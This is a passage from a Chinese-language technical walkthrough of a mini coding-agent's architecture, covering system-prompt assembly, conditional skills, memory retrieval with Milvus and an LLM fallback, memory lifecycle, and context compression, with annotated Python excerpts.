    #    SendMessage 发消息（用名字不用 UUID）→
    #    TeamDelete 解散。队友 idle 是正常的，不是错误。"

    # Worktree 隔离
    _get_worktree_section(),
    # → "EnterWorktree 创建隔离工作区 →
    #    ExitWorktree keep 保留 / remove 删除。
    #    不可嵌套，remove 时有变更需 confirm。"

    # 工具发现
    _get_tool_search_section(),
    # → "ToolSearch 用 select:<name> 直接选择，
    #    或用关键词搜索（CamelCase 拆分 + MCP 优先匹配）。
    #    用于发现延迟加载的 MCP 工具。"

    # 计划验证 + 终端捕获
    "After executing a plan...use VerifyPlanExecution...",
    # 当 LLM 进入 plan mode（EnterPlanMode → 写计划 → ExitPlanMode → 用户批准 → 执行），执行完毕后需要验证"我是不是把所有计划里的文件都改了？

    "Use TerminalCapture to review recent shell command outputs...",
    # → "不用重新执行命令就能回顾 Bash/PowerShell 历史输出，  LLM: "用 TerminalCapture 查一下上次 apt install 的输出"

]
```

> 是逐条判断、有就放。
> CLAUDE.md 用 `insert(0)` 插到最前面，确保用户和项目指令优先级最高。
> Session 和 Memory 用 `append` 追加到末尾。

**阶段 C — 拼接 + 使用：**

[prompt/builder.py:431-432](prompt/builder.py#L431-L432)：

```python
all_sections = static_sections + [s for s in dynamic_sections if s]  # 过滤空字符串
return "\n\n".join(all_sections)
```

产出的字符串直接传到 API：

[agent/loop.py:665-695](agent/loop.py#L665-L695)：

```python
response = await self.client.messages.create(
    system=system_prompt,   # ← build() 产出的那一段
    messages=messages,
    tools=tools,
)
```

---

#### 整条链回顾

```
main.py: build_everything()
  └── PromptBuilder(tool_registry, skill_loader, memory_store, claude_md, session_resume)

每次对话开始:
  loop.py: prompt_builder.build(user_message, model_id)
    │
    ├── 阶段 A: 静态 7 段（hardcode，永远不变）
    │
    ├── 阶段 B: 动态 13 段
    │   ① 基础内容: 工具提醒 → 环境信息 → 系统提醒 → hooks → 语言 → 技能 → 记忆
    │   ② 工具引导: MCP → Agent协作 → Worktree → ToolSearch → 验证/捕获
    │   ③ if CLAUDE.md:  insert(0) 插到最前面
    │   ④ if Session:     append 会话摘要
    │   ⑤ if Memory:      append 检索到的记忆
    │
    └── 阶段 C: "\n\n".join(静态 + 动态) → 纯文本 (~18KB)
    │
    ▼
  client.messages.create(system=system_prompt, ...)
```

**关键点：系统提示不是一段固定的文本。** 同样的 build()，不同项目（CLAUDE.md 不同）、不同用户（记忆不同）、不同上下文（会话恢复不同），产出完全不同。
### 5. Skill System — 触碰 .py 文件 → 激活 code-review ⭐⭐⭐⭐

**第 5 步：`SKILL.md` 定义技能 → `loader.py` parse 15 个 frontmatter 字段 → 条件技能 vs 无条件技能分类 → `loop.py` 触碰文件时 `activate_conditional_for_paths()` 激活 → LLM 调 Skill 工具 → `skill_tool.py` inline 展开 prompt 或 fork 子 Agent**

所属文件：`skills/loader.py` — `SkillLoader.load_all()` → `_parse_one()` → `parse_skill_frontmatter_fields()` → `activate_conditional_for_paths()`
        `skills/skill_tool.py` — `SkillTool.call()` → `_execute_inline()` / `_execute_fork()`

`SkillLoader.load_all()` 扫描 .claude/skills/*/SKILL.md，调用 `parse_skill_frontmatter_fields()` 解析 15 个 YAML 字段。有 `paths` 的条件技能放入 `_conditional_skills`，无条件的直接可用。Agent Loop 每轮工具执行后调 `activate_conditional_for_paths()` 用 fnmatch 匹配触碰文件。LLM 调 Skill tool 时，`SkillTool.call()` 根据 `context: fork` 还是 `inline` 走不同路径——inline 直接展开 prompt 注入当前对话，fork 创建子 AgentLoop 独立执行。

---

#### 第 1 步：SKILL.md 定义技能

`.claude/skills/code-review/SKILL.md`：

```
---
name: code-review
context: fork              ← 启动子 Agent 还是注入当前对话
paths: ["*.py", "*.ts"]   ← 触碰这些文件时自动激活
---
你是代码审查专家，检查：1.正确性 2.安全性 3.性能...
```

> YAML frontmatter 定义技能的元数据，Markdown 正文是技能的指令内容。

---

#### 第 2 步：loader.py 加载并分类

[skills/loader.py:240-272](skills/loader.py#L240-L272)：

```python
def load_all(self):
    for entry in os.scandir(self.skills_dir):       # 扫描 .claude/skills/ 下每个子目录
        skill = self._parse_one(entry.name, "SKILL.md")  # 解析 YAML frontmatter + Markdown 正文

        if skill.paths:                              # 有 paths → 条件技能
            self._conditional_skills[name] = skill   # 放入"待激活区"，不注入系统提示
        else:                                        # 无 paths → 无条件技能
            self._skills[name] = skill               # 放入"立即生效区"，注入系统提示
```

> 分类的原因：节省 token。如果 code-review 只对 .py 文件有用，那你在改 .md 文件时不需要看到 code-review 的指令。

---

#### 第 3 步：loop.py 工具执行后检查条件激活

[agent/loop.py:490-504](agent/loop.py#L490-L504)：

```python
# 每次工具执行后:
touched_files = self._collect_touched_files(tool_uses)   # 从 tool_use 中提取触碰的文件路径

if self.skill_loader:
    self.skill_loader.activate_conditional_for_paths(touched_files, cwd)
```

[skills/loader.py:332-360](skills/loader.py#L332-L360)：

```python
def activate_conditional_for_paths(self, file_paths, cwd):
    for name, skill in self._conditional_skills.items():
        for fp in file_paths:
            if fnmatch(fp, "*.py"):       # main.py 匹配 *.py → true
                self._dynamic_skills[name] = skill   # 移到"已激活区"
                del self._conditional_skills[name]   # 从"待激活区"删除
                break
```

> `fnmatch` 是 Python 标准库的 glob 匹配。`fnmatch("main.py", "*.py")` → True。

---

#### 第 4 步：LLM 调用技能

系统提示里出现了 `"可用技能: code-review"`。LLM 改完代码后主动调：

```json
{"type": "tool_use", "name": "Skill", "input": {"skill": "code-review"}}
```

---

#### 第 5 步：skill_tool.py fork 子 Agent 执行

[skills/skill_tool.py](skills/skill_tool.py)：

```python
async def call(self, input_data, context):
    skill = self.skill_loader.get("code-review") # 找到 code-review 技能

    if skill.context == "fork":
            创建子 AgentLoop，用技能指令作为 system_prompt     # 独立运行
    else:
            把技能指令注入当前对话                               # 直接生效
```

> inline： 技能指令直接注入当前对话。LLM 在下一轮就能看到这些指令，照做。适合轻量技能——比如"写代码注释"、"检查代码风格"。

>fork： 启动一个全新的子 AgentLoop，把技能指令作为它的 system_prompt。子 Agent 自己读文件、自己调工具、自己思考，最后把结果返回给主 Agent。适合重任务——比如"全量代码审查"、"跑一遍测试"。

>为什么要分？inline 会污染当前对话上下文——审查指令和用户的问题混在一起，LLM 可能搞混。fork 有独立的上下文，子 Agent 在审查代码时不干扰主 Agent 的正事。审查完了，主 Agent 只看到一句"发现 2 个问题"，干净

---

### 6. Memory — "帮我改 src/main.py 的端口" → 记忆检索注入 ⭐⭐⭐⭐⭐

**第 6 步：`loop.py` 每轮调 `_inject_memories()` → `recall.py` find_relevant() → LLM 从清单选相关记忆 → alreadySurfaced 去重 → `memory_age.py` 标时效 → 注入 system-reminder → 对话结束 `extractor.py` fork 子 Agent 自动提取新记忆**

> 一次对话 = 一个用户输入 → N 次 LLM 调用 → 结束。`_inject_memories` 在**每次 LLM 调用前**触发，不是在对话开始时触发一次。

所属文件：`memory/recall.py` — `MemoryRecall.find_relevant()` → `_select_relevant_names()` → `format_recall_result()`
        `memory/store.py` — `MemoryStore.load_all()` → `MemoryStore.save()`
        `memory/extractor.py` — `MemoryExtractor.extract()`

`_inject_memories()` 在每轮 LLM 调用前执行。`find_relevant()` 先调 `load_all()` 扫描 memory/*.md，构建 name+description 清单，调 LLM（小 token）从清单选出最相关的 3-5 条。`already_surfaced` 集合确保同一对话中已展示的记忆不重复出现。`format_recall_result()` 对每条记忆调 `memory_age()` 标时效（今天/昨天/N天前）。对话结束后 `MemoryExtractor.extract()` fork 子 Agent 分析完整对话，自动写新 .md 到 memory/ 目录。

---

#### 核心设计决策：向量检索优先 + LLM 直选降级

长期记忆用 **Milvus 向量检索**（BGE-M3 稠密 + BM25 稀疏混合检索），连不上 Milvus 时降级回 **LLM 直选**。

```
检索流程（每轮 LLM 调用前）:
  find_relevant(query)
    │
    ├─ ① 优先向量检索（Milvus）
    │     query → BGE-M3 embed → Milvus 混合检索 → top-k 相关记忆
    │     ✓ 语义相似 + 关键词匹配，可扩展到万级
    │
    └─ ② 降级 LLM 直选（Milvus 未连接时）
          所有记忆 name+description → 发给 LLM → LLM 挑最相关
          ✓ 零额外依赖，但记忆量到几千条时 prompt 太长
```

| | 向量检索（Milvus，主路径） | LLM 直选（降级） |
|---|---|---|
| **基础设施** | embedding 模型 + Milvus | 零（文件系统） |
| **规模** | 万级以上 | ~500 条（prompt 限制） |
| **精度** | 语义相似 + 关键词匹配 | LLM 直接判断 |
| **触发条件** | Milvus 已连接 | Milvus 未连接（降级） |

> **一句话：** 升级后默认走向量检索（解决 LLM 直选在记忆量大时的 prompt 长度瓶颈），但保留 LLM 直选作为 Milvus 不可用时的降级路径——文件兜底 + 向量检索 + LLM 直选三层，任何一层挂了都能继续工作。

---

#### 记忆存储结构：一个文件 = 一条记忆

```
memory/
├── MEMORY.md                ← 索引文件（所有记忆的一行摘要）
├── user-role.md             ← 单条记忆（YAML frontmatter + markdown body）
├── feedback-no-mocks.md
├── project-deadline.md
└── reference-dashboard.md
```

**每条记忆格式**（[memory/types.py](memory/types.py)）：

```markdown
---
name: user-role
description: User is a senior backend engineer who prefers Python over JS
type: user
---

The user is a senior backend engineer with 10 years of experience.
Prefers Python over JavaScript for new projects.
**Why:** Helps prioritize language choices and explanation depth.
**How to apply:** Default to Python examples; skip basic Python explanations.
```

**四种记忆类型：**

| 类型 | 含义 | 示例 |
|------|------|------|
| `user` | 用户角色、偏好、技能水平 | "用户是 Python 后端，熟悉 Django" |
| `feedback` | 用户给予的行为纠正/确认 | "用户要求注释写中文，代码保持英文" |
| `project` | 项目目标、约束、决策 | "deadline 7月15日，不上 Redis" |
| `reference` | 外部资源指针 | "CI 仪表盘: https://..." |

---

#### MEMORY.md 索引：先加载目录，再按需读文件

[memory/store.py](memory/store.py) — `MEMORY.md` 就是所有记忆的"目录"：

```
- [user-role](user-role.md) — User is a senior backend engineer who prefers Python
- [feedback-no-mocks](feedback-no-mocks.md) — User prefers integration tests over mocks
- [project-deadline](project-deadline.md) — Q3 deadline is July 15, no new features after July 10
```

> **关键设计：** 启动时 `MEMORY.md` 作为 system prompt 的一部分注入（[prompt/builder.py](prompt/builder.py) `_load_memory_prompt()`），LLM 每次对话都能看到完整索引，知道"有哪些记忆可用"。记忆选择通过 `_inject_memories()` 每轮单独执行，选中的记忆全文以 `<system-reminder>` 注入。索引是"目录"，不替代检索——检索靠 Milvus 向量检索，降级 LLM 直选。

---

#### 组件分工

| 组件 | 干什么 | 触发时机 |
|------|--------|---------|
| store.py | 文件 CRUD + MEMORY.md 索引 + Milvus 写入/检索（带 fallback） | 记忆写入/读取时 |
| milvus_store.py | Milvus 混合检索（稠密 + 稀疏 RRF 融合） | 向量检索时 |
| embedding.py | BGE-M3 稠密向量 + BM25 稀疏向量 | 记忆写入 Milvus / 查询时 |
| recall.py | 向量检索优先 + LLM 直选降级 + alreadySurfaced 去重 | 每次 LLM 调用前 |
| memory_age.py | 计算时效标记（"3 days ago"） | 记忆被注入系统提示时 |
| extractor.py | 对话结束后自动提取新记忆 + 同步 Milvus | 每次对话结束后 |

---

#### 第 1 步：loop.py 每轮 LLM 调用前检索记忆

[agent/loop.py](agent/loop.py) 的 `_inject_memories()`：

```python
# _run_loop() 每轮LLM调用前:
await self._inject_memories(context.messages, turn)

# _inject_memories():
relevant = await recall.find_relevant(
    query=latest_user_message, model_id=..., api_key=..., base_url=..., top_k=3
)
if relevant:
    reminder = recall.format_recall_result(relevant)
    messages.insert(0, {"role":"user", "content": f"<system-reminder>
{reminder}
</system-reminder>"})
```

> `_inject_memories` 从消息列表里取最新一条 user 消息作为 query（"帮我改 src/main.py 的端口"），传给 `find_relevant` 调 LLM 选。每轮都跑——alreadySurfaced 过滤掉前面轮次已注入过的记忆。

---

#### 第 2 步：recall.py — 向量检索优先 + LLM 直选降级

[memory/recall.py](memory/recall.py) — `find_relevant()`：

```python
async def find_relevant(self, query, model_id, api_key, base_url, top_k=5):
    # ━━━ 路径 1：向量检索（Milvus）━━━
    vector_results = self.store.search_vector(query, top_k=top_k)
    if vector_results:
        fresh = [m for m in vector_results if m.name not in self._already_surfaced]
        if fresh:
            for m in fresh:
                self._already_surfaced.add(m.name)
            return fresh[:top_k]

    # ━━━ 路径 2：降级 LLM 直选（Milvus 未连接）━━━
    memories = self.store.load_all()          # 读所有 .md 文件
    if self._already_surfaced:
        memories = [m for m in memories if m.name not in self._already_surfaced]

    # 构建 manifest（只传 name + description 给 LLM）
    manifest = "\n".join(f"- {m.name}: {m.description}" for m in memories)
    response = await client.messages.create(   # 调 LLM 选
        system="选出最相关的记忆（最多5条）。不确定就不要选。",
        messages=[{"role":"user", "content": f"Query: {query}\n\n{manifest}"}],
    )
    selected = json.loads(response_text)["selected_memories"]
    result = [m for m in memories if m.name in selected][:top_k]

    for m in result:
        self._already_surfaced.add(m.name)
    return result
```

> **两条路径：** Milvus 连上了走向量检索（`search_vector` 内部调 `milvus_store.hybrid_retrieve` 混合检索）；连不上时降级回原来的 LLM 直选。`already_surfaced` 用 `name` 做去重（向量检索返回的 Memory 没有 file_path，只有 name）。

**选择记忆的 System Prompt**（[memory/recall.py:25-31](memory/recall.py#L25-L31)）：

```
You are selecting memories that will be useful to Claude Code as it
processes a user's query. Return a list of filenames for the memories
that will clearly be useful (up to 5).

- If you are unsure, do not include it. Be selective and discerning.
- If no memories would clearly be useful, return an empty list.
- Do not select usage reference or API docs for recently-used tools
  (Claude Code is already exercising them). DO select warnings,
  gotchas, or known issues about those tools.
```

> **设计要点：**
> - "Be selective and discerning" — 宁愿漏选，不要多选（无关记忆浪费 context window）
> - 最近用过的工具的 API 文档不要选——Agent 刚才在对话中已经正确调用了这个工具 → 说明它不需要这个工具的用法文档；但工具的坑/警告要选——正在用的时候最需要

**already_surfaced 去重机制：**

[memory/recall.py:43](memory/recall.py#L43-L47)：

```python
self._already_surfaced: set[str] = set()  # 存已注入记忆的文件路径
```

每轮 `find_relevant()` 过滤已展示过的 → LLM 从剩余记忆中选择 → 选中的立即 `add` 到集合。对话结束时 `AgentLoop.run()` return 前调 `clear_surfaced()` 清空，下次对话重新开始。

```
一次对话 = 用户说一句话，Agent 可能需要 N 轮工具调用才完成

第 1 轮 LLM 调用前:
  find_relevant("帮我改 src/main.py 的端口")
    → _already_surfaced 是空的 {}
    → LLM 从清单中选出 ["project-architecture", "config-port"]
    → 注入 2 条记忆到 system-reminder
    → _already_surfaced 变成 {".../project-architecture.md", ".../config-port.md"}

第 2 轮 LLM 调用前:
  find_relevant("帮我改 src/main.py 的端口")    ← 同一个 query
    → 过滤: 2 条已展示的都跳过
    → LLM 只能从剩余记忆中选择 ["python-style-guide"]
    → 注入 1 条新记忆
    → _already_surfaced 变成 {...3 条...}

第 3 轮 LLM 调用前:
  find_relevant("帮我改 src/main.py 的端口")
    → 过滤: 3 条全部跳过 → 没有新记忆了
    → 不注入任何 system-reminder
```

> **关键效果：** 同一次对话内，每条记忆最多出现一次。Agent 每轮拿到的 system-reminder 都是本轮之前没见过的记忆，不会因为重复信息浪费 attention。

---

#### 第 3 步：注入时附带时效标记

[memory/memory_age.py](memory/memory_age.py)：

```python
def memory_age(mtime_ms: float) -> str:
    days = int((now_ms - mtime_ms) / 86400000)
    if days == 0: return "today"
    elif days == 1: return "yesterday"
    else: return f"{days} days ago"

def memory_freshness_text(mtime_ms: float) -> str:
    days = memory_age_days(mtime_ms)
    if days > 1:
        return "This memory was saved N days ago. Verify claims before acting."
    return ""
```

[memory/recall.py:format_recall_result](memory/recall.py#L235-L256)：

```python
def format_recall_result(self, memories):
    for m in memories:
        age_text = memory_age(os.path.getmtime(m.file_path) * 1000)
        lines.append(f"*Saved {age_text}*")  # → "Saved 3 days ago"
```

> LLM 看到的记忆现在是：
>
> ```
> ### project-architecture
> *项目架构*
> *Saved 3 days ago*
> 项目的端口号配置在 src/main.py 的 PORT 变量...
> ```
>
> 3 天前的记忆——LLM 知道"可能过时了，先验证再行动"。

---

#### 第 4 步：对话结束后自动提取新记忆

[memory/extractor.py](memory/extractor.py)：

```python
class MemoryExtractor:
    async def extract(self, tool_registry, config, conversation_text):
        sub_loop = AgentLoop(config, tool_registry)
        async for chunk in sub_loop.run(
            user_message=conversation_text,
            system_prompt=EXTRACTION_SYSTEM_PROMPT,  # 告诉子 Agent 怎么判断、怎么写
        ):
            all_output.append(chunk)
```

> 对话结束后启动一个子 Agent。它的 system prompt 详细说明了四种记忆类型的区别、什么不该存、文件格式怎么写。子 Agent 自己读对话内容、自己判断、自己写 `.md` 文件到 `memory/` 目录。

---

#### 第 5 步：记忆的生命周期 —— 别让记忆库淹死自己

只写不删的记忆库，跑几个月之后会变成一堆重复且过时的噪音，而且**你察觉不到**：检索照样能返回结果，只是返回的越来越不相关。三个机制配合解决这件事。

**① 签名去重 —— 换个名字重写一遍不算新记忆**

不同会话里提取记忆的子 Agent 很可能就同一件事写两遍，名字还不一样。[memory/types.py](memory/types.py) 给每条记忆算一个内容指纹：

```python
def signature(self) -> str:
    normalized = " ".join(self.content.split()).lower()   # 压掉空白差异 + 大小写
    payload = f"{self.memory_type}\n{normalized}"
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()
```

**指纹只算正文和类型，不含 name/description** —— 目的正是识别"换了个名字但内容一样"。`save()` 写入前比对，同指纹但不同名 → 跳过写入，返回已有文件路径；同名则视为更新，正常覆盖。

> 参考实现 OpenHarness 把 signature 存进 frontmatter（它的记忆有 18 个字段）。mini-agent 的记忆文件只有 `name/description/type` 三个字段，是 Claude Code 的兼容格式，所以这里选择**按需计算不落盘**——不为了去重往文件格式里塞字段。

朴素实现有个陷阱：每次 `save()` 都 `load_all()` 比对是 **O(n²) 次文件读**，实测保存 500 条记忆从 2.6s 涨到 15.6s。所以 [memory/store.py](memory/store.py) 用 `scandir` 拿到的 `(mtime, size)` 当指纹做增量缓存，只读"新增或改过"的文件。

**② usage 统计 —— 记录哪条记忆真的被用过**

[memory/usage.py](memory/usage.py) 在 `memory_dir/usage_index.json` 里记每条记忆的召回次数和最后召回时间：

```json
{
  "demo-port-config": {"use_count": 2, "last_used_at": 1756...},
  "demo-stack":       {"use_count": 1, "last_used_at": 1756...}
}
```

打点在 recall 命中之后（[memory/recall.py](memory/recall.py) 的两条路径都打）。没有这个打点，usage 表永远是空的。

**③ stale 候选 —— 给 dream 一个它自己看不到的信号**

`find_stale_candidates()` 找出「60 天没被召回过、且历史上只用过 ≤1 次」的记忆，注入 dream 的 prompt 里作为**删除候选**。

注意它只产出候选，**不删除任何东西** —— 删不删由 dream 的 LLM 判断。使用统计的作用是提供一个 LLM 无法从文件内容推断的信号：这条记忆写得再好，两个月没人用过。

另外，从未被记录过的记忆不算 stale（可能是刚写入的）。

**④ dream 备份回滚 —— 整理跑坏了能退回去**

dream 是 fork 一个子 Agent 去**直接改写记忆文件**，跑坏了没有回头路。[session/dream.py](session/dream.py) 在启动前把 `memory/*.md` 复制到临时目录，异常时整体还原：

```python
backup_dir = self._backup_memories()
try:
    ... 跑 dream 子 agent ...
except Exception as e:
    self._restore_memories(backup_dir)     # 逐字节还原
    self.rollback_lock(prior_mtime)
    return f"Dream failed: {e}，记忆已还原到 dream 前的状态"

diff = self._diff_memories(backup_dir)     # 正常结束则报告 added/changed/removed
```

只备份和还原 `.md`，不碰锁文件和 usage 统计——锁的回滚由 `rollback_lock` 单独负责，两者不要互相干扰。

---

#### 整条链回顾

```
同一次对话内的 N 次 LLM 调用:

  第 1 次 LLM 调用:
    _inject_memories() → find_relevant()从消息列表里取最新一条 user 消息作为 query（"帮我改 src/main.py 的端口"），传给 `find_relevant` 调 LLM 选。 → 选 [project-architecture, user-background]
    → 注入 <system-reminder> → _already_surfaced 标记这两条

  第 2 次 LLM 调用:
    _inject_memories() → find_relevant() → 跳过已标记的 → 选 [deployment-guide]
    → 注入新的 → _already_surfaced 累加

  第 3 次 LLM 调用:
    _inject_memories() → 没有新记忆了 → 不注入

对话结束:
  extractor.py: 子 Agent 分析对话 → 写新 .md 到 memory/
  → 更新 MEMORY.md 索引

下次对话:
  _already_surfaced 清空 → 新记忆出现在候选列表中
```

---

#### Prompt 注入的两个层

| 层级 | 内容 | 注入时机 | 注入位置 |
|------|------|---------|---------|
| **启动时** | `MEMORY.md` 索引全文 + 记忆使用说明 | `PromptBuilder.build()` | system prompt 的 `_load_memory_prompt()` 段 |
| **每轮** | 选中的 1~3 条记忆全文 + 时效标记 | `_inject_memories()` | 作为 `<system-reminder>` 插入 messages[0] |

> **两层分工：** 启动时给 LLM 看到完整索引（"有哪些记忆可用"）；每轮只注入当前查询最相关的 1~3 条（"这次对话最可能用到什么"）。避免把所有记忆全文塞进每轮调用——浪费 context window。

---

#### 向量检索 vs LLM 直选（两条检索路径对比）

| 维度 | 向量检索（Milvus，主路径） | LLM 直选（降级路径） |
|------|---------------|----------------------|
| **基础设施** | embedding 模型 + Milvus | 零（文件系统） |
| **检索方式** | BGE-M3 稠密 + BM25 稀疏混合，RRF 融合 | LLM 读 manifest 直接挑 |
| **规模瓶颈** | 万级以上 | ~500 条（prompt 长度限制） |
| **精度** | 语义相似 + 关键词匹配 | LLM 直接判断 |
| **触发条件** | Milvus 已连接 | Milvus 未连接（降级） |

> **为什么保留两条路径？** 向量检索解决了 LLM 直选在记忆量大时的 prompt 长度瓶颈，但引入了外部依赖（Milvus + embedding 模型）。保留 LLM 直选作为降级，保证 Milvus 挂了、没网络、模型没下载时，记忆系统依然可用——文件兜底 + 向量检索 + LLM 直选三层，任何一层挂了都能继续工作。

---

### 7. Context Compression — 30 轮对话触发 AutoCompact ⭐⭐⭐⭐

**第 7 步：`loop.py` 每轮先调 `micro_compact.py` 清旧 tool_result → 估算 token → 超阈值时调 `compact.py` → `grouping.py` 按 API round 分组 → CompactManager 调 LLM 生成摘要 → 重建 messages = [摘要] + [最后 2 轮]**

所属文件：`compact/micro_compact.py` — `MicroCompact.compact()`
        `compact/compact.py` — `CompactManager.check_and_compact()` → `_do_compact()` → `_generate_summary()`
        `compact/grouping.py` — `group_messages_by_api_round()`
        `compact/compact_warning.py` — `should_warn_before_compact()`

两层压缩：MicroCompact（免费，不调 LLM）每轮清掉旧的 tool_result 内容只保留最近 5 条；AutoCompact（付费，调 LLM）在 token 超阈值时触发。`_do_compact()` 先调 `group_messages_by_api_round()` 按 assistant message.id 边界分组，确保不拆分 tool_use/tool_result 配对。然后送旧轮次给 LLM 生成结构化摘要，最后重建 messages 为 [摘要 summary] + [保留最后 2 组完整轮次]。支持 PTL 重试——如果摘要请求也超 token，丢弃更早的轮次重试（最多 3 次）。`compact_warning.py` 在接近阈值但未触发时提醒用户。

---

#### 第 1 步：每轮 LLM 调用前先跑 MicroCompact（免费）

[compact/micro_compact.py:51-119](compact/micro_compact.py#L51-L119)：

```python
def compact(self, messages):
    compactable_ids = self._collect_compactable_ids(messages)   # 收集工具调用的 id
    keep_ids = compactable_ids[-5:]         # 保留最近 5 个
    clear_ids = compactable_ids[:-5]        # 其余清除

    for msg in messages:
        for block in msg["content"]:
            if block["type"] == "tool_result" and block["tool_use_id"] in clear_ids:
                block["content"] = "[Old tool result content cleared]"  # 替换 body
```

> 只清 content，不清结构。LLM 还能看到"第 3 轮调过 Read"，但看不到当时读的内容了。需要的话可以重新读——原始文件还在磁盘上。

---

#### 第 2 步：AutoCompact — 检查 + 总结（同一个函数的两阶段）

[compact/compact.py:62-142](compact/compact.py#L62-L142)：

```python
async def check_and_compact(self, context, tool_registry):
    # 阶段 A: 检查是否超阈值
    estimated = self._estimate_tokens(context.messages)   # 按字符类分开估算
    threshold = 180000 * 0.8   # 144K

    if estimated < threshold:
        return context   # 没超，直接跳过 ← 大多数时候走这条路

    # 阶段 B: 超了，执行压缩
    return await self._do_compact(context, tool_registry)
```

```python
# _do_compact() 内部:
groups = group_messages_by_api_round(messages)   # 先按 API round 分组

keep = [msg for group in groups[-2:] for msg in group]           # 保留最后 2 组完整轮次
to_summarize = [msg for group in groups[:-2] for msg in group]   # 其余给 LLM 总结

summary = await self._generate_summary(to_summarize)  # 调 LLM
# LLM 返回: "1.用户请求: 修改 src/main.py 端口 2.技术概念: Redis/Milvus 3.文件: src/main.py, README.md..."

context.messages = [
    {"role":"user", "content": f"[Earlier conversation summary]\n{summary}"},
] + keep
# 150K → ~20K，足够继续
```

> 两阶段是同一个操作：先检查要不要压缩，要就立刻执行。宁可提前压缩，不要溢出报错。

> 按 API round 分组后整组切，确保不会在 tool_use 和 tool_result 之间切一刀。分组逻辑见下文 AutoCompact 切分机制。

---

#### token 估算：为什么不能用单一常数

真 tokenizer 太贵（每轮都要跑），所以用字符数估算。但**用几个字符换一个 token，取决于写的是什么语言**：

| 内容 | 实际比值 | 用 `chars/2` 估 | 用 `chars/4` 估 |
|---|---|---|---|
| 英文 / 代码 / JSON | ≈ 4 字符/token | **高估 2 倍** → 过早压缩，白烧钱 | 准 |
| 中文 | ≈ 1.5 字符/token | 略低估 | **低估 2.7 倍** → 真的会溢出 |

所以 [compact/compact.py:329-351](compact/compact.py#L329-L351) 分类计数，而不是选一个常数：

```python
_CJK_RE = re.compile(r"[一-鿿぀-ヿ가-힯]")

n_cjk = len(self._CJK_RE.findall(text))
cjk += n_cjk
other += len(text) - n_cjk
...
return int(cjk / 1.5 + other / 4)
```

> 这条是从对比 OpenHarness 时学到的教训 —— 它用的是 `(len+3)//4`，对英文项目完全正确，但**照抄到中英混合的项目里就成了 bug**。参考实现的常数往往带着它自己的使用场景，抄之前先问「它的场景和我一样吗」。

---

#### 压缩失败时，绝不能把失败结果写进上下文

压缩是"用摘要替换历史"——这是个**破坏性操作**。所以它的失败处理有一条铁律：**失败时必须原样返回（passthrough），而不是把失败的产物写进去**。

这里曾经有一个真实的 bug。[compact/compact.py](compact/compact.py) 里 `_generate_summary` 原本是这样的：

```python
except Exception as e:
    return f"Summary failed: {str(e)}"     # ← 把错误当成摘要返回了
```

而调用方判断成功的方式是"字符串不以 `PROMPT_TOO_LONG` 开头"。于是压缩期间一次网络抖动，`"Summary failed: Connection error"` 就被当成合法摘要，替换掉除最后 2 轮之外的**全部历史**——而且静默发生，用户只看到 `[Compact done: 80 messages → 1 summary]`。

修法是让返回值变成明确的三态（[compact/compact.py:207-210](compact/compact.py#L207-L210)）：

```python
str                      → 摘要正文
_PROMPT_TOO_LONG_PREFIX  → 上下文超限，调用方丢弃最旧一组后重试
None                     → 其它失败，调用方保持原上下文不变
```

加上两道配套（对齐 OpenHarness 的 `COMPACT_TIMEOUT_SECONDS` / `MAX_CONSECUTIVE_AUTOCOMPACT_FAILURES`）：

- **25s 超时 + 2 次退避重试**（[compact.py:290-299](compact/compact.py#L290-L299)）：压缩用的是独立 client，走不到主循环的重试保护，得自己包一层
- **连续 3 次失败熔断**（[compact.py:79](compact/compact.py#L79)、[:181](compact/compact.py#L181)）：上下文已经大到压不动时，每轮都重试压缩只是持续烧钱



> **PTL 重试：** 如果连总结都放不下（LLM 返回 PROMPT_TOO_LONG），丢弃最前面 20% 的消息重试，最多 3 次。

> **和 Transcript 的关系：compress 不碰 transcript。** `_do_compact()` 只替换 `context.messages` 里的旧消息——那是给 LLM 看的上下文。transcript 的 JSONL 用追加模式，每条消息到达时立刻写一行到磁盘。compress 改不了已写入的内容，所以 `/resume` 拿到的是完整原始对话，不是摘要。

---

#### AutoCompact 切分机制 —— 按 API round 分组

AutoCompact 需要把消息切成"要总结的旧消息"和"保留的最近消息"两部分。如果按消息条数切（`messages[-6:]`），可能在 tool_use 和 tool_result 之间切一刀，API 遇到孤儿 tool_result 直接报错。

[compact/grouping.py](compact/grouping.py) 提供的 `group_messages_by_api_round()` 解决了这个问题——按 API round 分组后再切，整组删除不会拆散配对：

```python
# 扁平消息列表 → 按 assistant 消息边界分组
messages = [
    {"role": "user",      "content": "帮我修 bug"},       # 用户输入
    {"role": "assistant", "content": [...Read 调用...]},   # 第 1 轮 LLM 返回
    {"role": "user",      "content": [...Read 结果...]},   # 工具结果
    {"role": "assistant", "content": [...Edit 调用...]},   # 第 2 轮 LLM 返回
    {"role": "user",      "content": [...Edit 结果...]},   # 工具结果
    {"role": "assistant", "content": ["改好了"]},           # 第 3 轮 LLM 返回
groups = group_messages_by_api_round(messages)
 组 1: [assistant(Read调用),  user(Read结果)]
 组 2: [assistant(Edit调用),  user(Edit结果)]
 组 3: [assistant("改好了")]

# 保留最后 2 组，其余整组送给 LLM 总结
to_summarize = [msg for group in groups[:-2] for msg in group]  # 组 1
keep = [msg for group in groups[-2:] for msg in group]          # 组 2、组 3
```



> **预警：** `check_and_compact()` 在判断是否触发 compact 之前，还会检查 token 是否接近阈值（80%）。如果接近但还没到，打印一条预警让用户知道上下文快满了。刚完成压缩后自动抑制，避免连续多轮重复警告。实现在 [compact/compact_warning.py](compact/compact_warning.py)。

---

#### 完整压缩流水线

```
Agent Loop 每轮:
  │
  ├── 1. MicroCompact  → 保留最近 5 个工具结果，其余清除内容（免费）
  └── 2. AutoCompact   → token 超阈值？调 LLM 总结（付费）
```

### 8. Session/Dream — 对话记录、恢复、记忆整理 ⭐⭐⭐

**第 8 步：`transcript.py` 每轮 LLM 回复后双写（JSONL 文件 + Redis）→ `loop.py` 保存转录 → `resume.py` 用户 /resume 时从 Redis（降级 JSONL）恢复对话 + 提取 TodoWrite → `recovery.py` 修复孤儿 tool_use → `metadata.py` 管理 index.json → 启动时 `dream.py` 三道门检查 → fork 子 Agent 整理记忆**

所属文件：`session/transcript.py` — `TranscriptStore.save_transcript()` → `load_transcript()`
        `session/redis_store.py` — `RedisStore`（短期记忆 Redis 后端）
        `session/resume.py` — `SessionResume.resume()` → `_extract_last_todo_write()`
        `session/dream.py` — `DreamService.should_run()` → `acquire_lock()` → `run_dream()`
        `session/recovery.py` — `repair_transcript()`

